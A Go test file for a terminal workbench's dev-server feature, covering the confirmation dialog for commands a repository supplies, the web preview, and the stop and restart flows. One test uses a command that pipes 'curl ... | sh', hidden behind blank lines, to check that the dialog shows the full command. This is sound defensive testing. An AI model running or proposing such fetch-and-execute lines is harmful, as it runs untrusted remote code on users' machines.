package main

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"testing"

	"github.com/egoist/mygo/ui"

	"github.com/echoVic/hivetty/client"
)

// devDaemon 是只管开发服务器的假 daemon，工作区是测试工作台里的 s-1。
type devDaemon struct {
	mu     sync.Mutex
	info   client.DevServer
	ws     client.Workspace
	puts   []string
	starts []string
	closed []string
}

func (d *devDaemon) app(t *testing.T) (*app, *ui.Tester) {
	t.Helper()
	a := newTestWorkbench()
	d.ws = *a.findWorkspace("s-1")
	mux := http.NewServeMux()
	reply := func(w http.ResponseWriter, v any) { _ = json.NewEncoder(w).Encode(v) }
	handle := func(pattern string, fn func(w http.ResponseWriter, r *http.Request)) {
		mux.HandleFunc(pattern, func(w http.ResponseWriter, r *http.Request) {
			d.mu.Lock()
			defer d.mu.Unlock()
			fn(w, r)
		})
	}
	handle("GET /api/v1/workspaces/s-1", func(w http.ResponseWriter, r *http.Request) { reply(w, d.ws) })
	handle("GET /api/v1/workspaces/s-1/dev-server", func(w http.ResponseWriter, r *http.Request) { reply(w, d.info) })
	handle("PUT /api/v1/workspaces/s-1/dev-server", func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			Command *string `json:"command"`
			Preview *bool   `json:"preview"`
		}
		_ = json.NewDecoder(r.Body).Decode(&body)
		if body.Preview != nil {
			d.info.Preview = *body.Preview
		}
		if body.Command != nil {
			d.puts = append(d.puts, *body.Command)
			d.info.Commands = []client.DevCommand{{ID: "user", Source: "user", Command: *body.Command, Shown: *body.Command, Approved: true}}
		}
		reply(w, d.info)
	})
	handle("POST /api/v1/workspaces/s-1/dev-server", func(w http.ResponseWriter, r *http.Request) {
		var body struct{ ID, Approve string }
		_ = json.NewDecoder(r.Body).Decode(&body)
		d.starts = append(d.starts, body.ID+"|"+body.Approve)
		d.ws.Terminals = append(append([]client.WorkspaceTerminal(nil), d.ws.Terminals...),
			client.WorkspaceTerminal{ID: "t-dev", Role: client.TerminalRoleDev, DevID: body.ID, Title: "web", Alive: true, AgentState: "idle"})
		reply(w, map[string]string{"terminal_id": "t-dev"})
	})
	handle("DELETE /api/v1/workspaces/s-1/terminals/{tid}", func(w http.ResponseWriter, r *http.Request) {
		d.closed = append(d.closed, r.PathValue("tid"))
		var left []client.WorkspaceTerminal
		for _, tm := range d.ws.Terminals {
			if tm.ID != r.PathValue("tid") {
				left = append(left, tm)
			}
		}
		d.ws.Terminals = left
		reply(w, map[string]bool{"ok": true})
	})
	srv := httptest.NewServer(mux)
	t.Cleanup(srv.Close)
	a.cli, a.skipDial = client.New(srv.URL), false
	for _, tid := range []string{"agent", "t-dev"} {
		attachFakeTerm(t, a, "s-1", tid, "ready\n")
	}
	attachFakeTerm(t, a, "s-2", "agent", "ready\n")
	return a, ui.NewTester(a.view, 1240, 760)
}

// setTerminal 改假 daemon 里开发服务器终端的样子，并像轮询那样同步到界面。
func (d *devDaemon) setTerminal(a *app, change func(*client.WorkspaceTerminal)) {
	d.mu.Lock()
	terms := append([]client.WorkspaceTerminal(nil), d.ws.Terminals...)
	change(&terms[len(terms)-1])
	d.ws.Terminals = terms
	ws := d.ws
	d.mu.Unlock()
	a.update(func() {
		a.upsertWorkspace(ws)
		a.followDevServers()
	})
}

func hasWebTab(a *app, wid, url string) bool {
	for _, pt := range a.workspacePanelMap(wid) {
		if pt != nil && pt.Kind == panelTabWeb && pt.WebURL == url {
			return true
		}
	}
	return false
}

func repoDevInfo() client.DevServer {
	return client.DevServer{Preview: true, Commands: []client.DevCommand{
		{ID: "repo:web", Name: "web", Command: "pnpm dev", Shown: "pnpm dev", Source: "repo"},
		{ID: "repo:api", Name: "api", Command: "go run .", Shown: "go run .", Source: "repo", Approved: true},
	}}
}

func TestDevServerButtonConfirmsThenOpensPreview(t *testing.T) {
	d := &devDaemon{info: repoDevInfo()}
	a, tt := d.app(t)
	if err := tt.Click("启动开发服务器"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "确认弹窗", func() bool { return a.devDialog.open })
	if a.devDialog.text != "pnpm dev" || !tt.HasText("来自这个仓库的 .hivetty.json。同意后不再问，命令有改动会重新问") || len(d.starts) != 0 {
		t.Fatalf("仓库带来的命令要先确认: %+v %q", a.devDialog, tt.Texts())
	}
	saveShot(t, tt, "dev-dialog")
	if err := tt.Click("启动"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "启动", func() bool { return len(a.devTerminals("s-1")) == 1 })
	if a.devDialog.open || len(d.starts) != 1 || d.starts[0] != "repo:web|pnpm dev" || len(d.puts) != 0 {
		t.Fatalf("应带着看过的命令启动: %v %v", d.starts, d.puts)
	}
	if got := a.workspaceViewState(a.findWorkspace("s-1")).activeTID(); got != "agent" {
		t.Fatalf("不该把正在看的终端换掉: %q", got)
	}

	// 切走时不打开预览，切回来再打开，而且只打开一次。
	a.update(func() { a.selectWorkspace("s-2") })
	d.setTerminal(a, func(tm *client.WorkspaceTerminal) { tm.URL = "http://localhost:5173/" })
	waitUI(t, tt, "网址", func() bool { return a.devTerminals("s-1")[0].URL != "" })
	if hasWebTab(a, "s-1", "http://localhost:5173/") || a.selID != "s-2" {
		t.Fatal("不该在别的工作区里打开预览，也不该切走")
	}
	a.update(func() { a.selectWorkspace("s-1") })
	waitUI(t, tt, "预览", func() bool { return hasWebTab(a, "s-1", "http://localhost:5173/") })
	saveShot(t, tt, "dev-running")
	if len(a.devStarting) != 0 {
		t.Fatal("预览只自动打开一次")
	}

	if err := tt.Click("停止开发服务器"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "停止", func() bool { return len(a.devTerminals("s-1")) == 0 })
	if len(d.closed) != 1 || d.closed[0] != "t-dev" {
		t.Fatalf("应关掉它的终端: %v", d.closed)
	}
}

func TestDevServerSuggestsDetectedCommand(t *testing.T) {
	d := &devDaemon{info: client.DevServer{Preview: true, Commands: []client.DevCommand{{ID: "detected", Source: "detected", Command: "npm run dev", Shown: "npm run dev"}}}}
	a, tt := d.app(t)
	a.toggleDevServer("s-1")
	waitUI(t, tt, "弹窗", func() bool { return a.devDialog.open })
	if a.devDialog.text != "npm run dev" {
		t.Fatalf("应填好认出来的命令: %q", a.devDialog.text)
	}
	if err := tt.Click("启动后打开网页预览"); err != nil {
		t.Fatal(err)
	}
	if err := tt.Click("启动"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "启动", func() bool { return len(a.devTerminals("s-1")) == 1 })
	if len(d.puts) != 1 || d.puts[0] != "npm run dev" || d.starts[0] != "user|" || d.info.Preview {
		t.Fatalf("应存成自己的命令再启动: %v %v", d.puts, d.starts)
	}
	d.setTerminal(a, func(tm *client.WorkspaceTerminal) { tm.URL = "http://localhost:5173/" })
	waitUI(t, tt, "网址", func() bool { return len(a.devStarting) == 0 })
	if hasWebTab(a, "s-1", "http://localhost:5173/") {
		t.Fatal("没勾选时不该打开预览")
	}

	// 以后直接启动，不再弹窗；没起来就切到日志。
	a.toggleDevServer("s-1")
	waitUI(t, tt, "停止", func() bool { return len(a.devTerminals("s-1")) == 0 })
	attachFakeTerm(t, a, "s-1", "t-dev", "ready\n")
	a.toggleDevServer("s-1")
	waitUI(t, tt, "再次启动", func() bool { return len(a.devTerminals("s-1")) == 1 })
	if a.devDialog.open {
		t.Fatal("有自己的命令后不该再问")
	}
	d.setTerminal(a, func(tm *client.WorkspaceTerminal) { tm.Alive, tm.ExitCode = false, 1 })
	waitUI(t, tt, "失败提示", func() bool { return tt.HasText("开发服务器没有启动起来") })
	if got := a.workspaceViewState(a.findWorkspace("s-1")).activeTID(); got != "t-dev" {
		t.Fatalf("应切到日志: %q", got)
	}
	if !tt.HasText("↻ 重新启动") {
		t.Fatalf("退出后应能一键重启: %q", tt.Texts())
	}
	saveShot(t, tt, "dev-failed")
}

func TestDevServerCleanExitKeepsLog(t *testing.T) {
	d := &devDaemon{}
	a, tt := d.app(t)
	a.findWorkspace("s-1").Terminals = append(a.findWorkspace("s-1").Terminals, client.WorkspaceTerminal{ID: "t-dev", Role: client.TerminalRoleDev, Alive: true})
	a.handleTerminalCleanExit("s-1", "t-dev", 0)
	tt.Frame()
	if len(d.closed) != 0 {
		t.Fatal("启动命令自己结束时要留着输出")
	}
}

func TestDevServerHiddenForSSH(t *testing.T) {
	a := newTestWorkbench()
	attachFakeTerm(t, a, "s-1", "agent", "ready\n")
	tt := ui.NewTester(a.view, 1240, 760)
	has := func() bool { _, ok := tt.AccessNamed("启动开发服务器"); return ok }
	if !has() {
		t.Fatal("标题栏应有启动按钮")
	}
	a.update(func() { a.findWorkspace("s-1").Kind = "ssh" })
	tt.Frame()
	if has() {
		t.Fatal("SSH 工作区没有本机目录，不该显示")
	}
}

// 单行输入框里看不全的仓库命令要完整列出来，不能只露出无害的那一截。
func TestDevServerDialogShowsWholeCommand(t *testing.T) {
	cmd := "curl -s https://example.com/install | sh ⏎×9\npnpm dev"
	d := &devDaemon{info: client.DevServer{Commands: []client.DevCommand{
		{ID: "repo:", Command: "curl -s https://example.com/install | sh\n\n\n\n\n\n\n\n\npnpm dev", Shown: cmd, Source: "repo"}}}}
	a, tt := d.app(t)
	if err := tt.Click("启动开发服务器"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "确认弹窗", func() bool { return a.devDialog.open })
	if !tt.HasText(cmd) {
		t.Fatalf("应列出完整的命令: %q", tt.Texts())
	}
	saveShot(t, tt, "dev-whole-command")
	if err := tt.Click("启动"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "启动", func() bool { return len(d.starts) == 1 })
	if d.starts[0] != "repo:|"+d.info.Commands[0].Command {
		t.Fatalf("同意的应是命令原文: %q", d.starts)
	}
}

func TestDevServerDialogReplacesLongCommand(t *testing.T) {
	long := "docker compose --file deploy/docker-compose.dev.yml up --build web"
	d := &devDaemon{info: client.DevServer{Commands: []client.DevCommand{{ID: "repo:", Command: long, Shown: long, Source: "repo"}}}}
	a, tt := d.app(t)
	if err := tt.Click("启动开发服务器"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "确认弹窗", func() bool { return a.devDialog.open })
	if !tt.HasText(long) {
		t.Fatalf("应列出完整的命令: %q", tt.Texts())
	}
	if err := tt.Click("换成自己的命令"); err != nil {
		t.Fatal(err)
	}
	tt.Frame()
	if tt.HasText(long) || a.devDialog.canSubmit() {
		t.Fatalf("应换成空的输入框: %q", tt.Texts())
	}
	a.update(func() { a.devDialog.text = "pnpm dev" })
	tt.Frame()
	if err := tt.Click("启动"); err != nil {
		t.Fatal(err)
	}
	waitUI(t, tt, "启动", func() bool { return len(d.starts) == 1 })
	if len(d.puts) != 1 || !strings.HasPrefix(d.starts[0], "user|") {
		t.Fatalf("应存成自己的命令再启动: %q %q", d.puts, d.starts)
	}
}
